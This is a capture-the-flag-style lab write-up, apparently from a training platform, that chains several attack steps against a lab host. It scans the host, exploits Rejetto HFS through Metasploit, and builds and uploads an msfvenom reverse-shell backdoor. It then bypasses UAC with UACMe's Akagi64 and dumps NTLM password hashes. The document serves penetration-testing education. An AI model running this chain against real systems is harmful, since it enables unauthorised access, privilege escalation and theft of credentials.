# UAC Bypass: UACMe

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a vulnerable server will be accessible at **demo.ine.local**.

Your task is to fingerprint the application using the tools available on the Kali machine and exploit the application using the appropriate Metasploit module. And then, bypass UAC using the UACME tool.

**Objective:** Gain the highest privilege on the compromised machine and get admin user NTLM hash.

**Note:** The UACMe tool is located in **"/root/Desktop/tools/UACME/"** directory.

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework
* UACME

## Writeup

```sh
nmap -sV -sC -O -p- -T4 demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (115).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use windows/http/rejetto_hfs_exec
set rhosts demo.ine.local
run
```

<figure><img src="../../../../../.gitbook/assets/image (116).png" alt=""><figcaption></figcaption></figure>

```sh
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.49.5 LPORT=6969 -f exe > 'backdoor.exe'
```

<figure><img src="../../../../../.gitbook/assets/image (117).png" alt=""><figcaption></figcaption></figure>

```sh
cd C:\\Users\\admin\\AppData\\Local\\Temp
upload /root/Desktop/tools/UACME/Akagi64.exe .
```

<figure><img src="../../../../../.gitbook/assets/image (118).png" alt=""><figcaption></figcaption></figure>

```shell
upload /root/backdoor.exe .
```

<figure><img src="../../../../../.gitbook/assets/image (119).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/multi/handler
set lhost 10.10.49.5
set lport 6969
set PAYLOAD windows/meterpreter/reverse_tcp
run
```

<figure><img src="../../../../../.gitbook/assets/image (121).png" alt=""><figcaption></figcaption></figure>

```sh
Akagi64.exe 23 C:\Users\admin\AppData\Local\Temp\backdoor.exe
```

<figure><img src="../../../../../.gitbook/assets/image (120).png" alt=""><figcaption></figcaption></figure>

```sh
hashdump
```

<figure><img src="../../../../../.gitbook/assets/image (122).png" alt=""><figcaption></figcaption></figure>
